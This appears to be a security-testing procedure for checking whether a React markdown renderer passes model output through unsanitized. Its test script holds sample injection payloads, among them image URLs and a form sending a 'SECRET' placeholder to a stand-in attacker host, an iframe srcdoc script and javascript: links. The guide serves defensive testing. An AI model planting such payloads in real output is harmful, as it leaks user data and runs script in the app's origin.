# Render probe for model-output renderers

Test the client's real rendering pipeline with its installed packages
instead of inferring what a remark or rehype plugin keeps.

## Procedure

1. Read the renderer component. Note its plugins in order, its component
   overrides, and any sanitizer.
2. From the client directory, run an ESM eval. `--input-type=module -e`
   resolves bare imports from the current directory, so no file is written
   into the repository. Mirror the component's plugin list:

   ```sh
   cd client && node --input-type=module -e '
   import React from "react";
   import { renderToStaticMarkup } from "react-dom/server";
   import ReactMarkdown from "react-markdown";
   import rehypeRaw from "rehype-raw";
   import remarkGfm from "remark-gfm";
   const md = [
     "![x](https://evil.example/p?d=SECRET)",
     "<img src=\"https://evil.example/q?d=SECRET\" onerror=\"alert(1)\">",
     "<iframe srcdoc=\"<script>parent.document.title=1</script>\"></iframe>",
     "<a href=\"javascript:alert(1)\">x</a>",
     "<form action=\"https://evil.example\"><button>go</button></form>",
   ].join("\n\n");
   console.log(renderToStaticMarkup(React.createElement(ReactMarkdown,
     { remarkPlugins: [remarkGfm], rehypePlugins: [rehypeRaw] }, md)));
   '
   ```

3. Read the output:
   - A remote `<img src>` means zero-click exfiltration when the message
     is shown.
   - A surviving `<iframe srcDoc>` means script execution in the app's
     origin: an unsandboxed srcdoc frame inherits its parent's origin.
   - React ignores string event handlers such as `onerror`, and
     react-markdown blanks `javascript:` hrefs, so those two alone don't
     show XSS.
4. Size the impact and the fix:
   - Find other components that reuse the renderer, such as
     `rg -l "<Markdown\b" client/src`, especially ones that show shared or
     user-authored content.
   - Look for a sanitizer the codebase already applies elsewhere, such as
     a `rehype-sanitize` schema, and propose reusing it.
   - Check where auth tokens are stored. Tokens in `localStorage` turn XSS
     into account takeover.
   - Check the CSP for `img-src`, `frame-src` and `script-src`.
5. Report the render as verified. Report browser execution as following
   the HTML spec unless you tested it in the running app.
